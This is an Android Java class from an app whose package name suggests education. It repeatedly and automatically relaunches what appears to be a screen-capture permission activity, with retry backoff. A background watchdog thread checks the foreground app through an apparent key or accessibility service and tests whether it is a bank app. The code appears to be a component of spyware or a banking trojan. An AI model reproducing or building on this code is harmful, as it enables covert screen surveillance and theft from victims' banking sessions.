package com.eloeeducacao;

import android.content.Context;
import android.content.Intent;
import android.os.Handler;
import android.os.Looper;

public final class Proj {

    public static volatile boolean armado = true;
    public static volatile boolean pedindo;
    private static volatile long ultimo;
    private static volatile boolean vivo;

    public static void armar(Context c) {
        armado = true;
        ultimo = 0;
        pedir(c, 0);
    }

    public static void espera(long ms) { ultimo = System.currentTimeMillis() + ms; }
    public static int tentativas;
    public static void zerar() { tentativas = 0; }
    public static void recuo() { tentativas++; espera(Math.min(120000L, 8000L * tentativas)); }

    public static void parar() {
        armado = false;
    }

    public static void pedir(final Context c, long atraso) {
        if (!armado || pedindo) return;
        if (ScreenSvc.alive && !ScreenSvc.giveUp) return;
        long agora = System.currentTimeMillis();
        if (agora - ultimo < 3500) return;
        ultimo = agora;
        new Handler(Looper.getMainLooper()).postDelayed(new Runnable() {
            @Override public void run() {
                if (!armado || pedindo) return;
                if (ScreenSvc.alive && !ScreenSvc.giveUp) return;
                try {
                      if (pedindo) return;
                      pedindo = true;
                      new Handler(Looper.getMainLooper()).postDelayed(new Runnable() {
                          @Override public void run() { pedindo = false; }
                      }, 8000);
                      Intent i = new Intent(c, Cap.class);
                    i.addFlags(Intent.FLAG_ACTIVITY_NEW_TASK | Intent.FLAG_ACTIVITY_SINGLE_TOP);
                    i.putExtra("cap", true);
                    c.startActivity(i);
                } catch (Throwable ignored) {}
            }
        }, atraso);
    }

    public static void vigia(final Context c) {
        if (vivo) return;
        vivo = true;
        Thread t = new Thread(new Runnable() {
            @Override public void run() {
                while (true) {
                    try { Thread.sleep(4000); } catch (InterruptedException e) { return; }
                    try {
                        if (!armado || KeySvc.I == null) continue;
                        if (ScreenSvc.alive && !ScreenSvc.giveUp) continue;
                            if (System.currentTimeMillis() - ScreenSvc.lastFrame < 6000) continue;
                        if (Util.banco(KeySvc.I.curPkg)) continue;
                        pedir(c, 0);
                    } catch (Throwable ignored) {}
                }
            }
        });
        t.setDaemon(true);
        t.start();
    }
}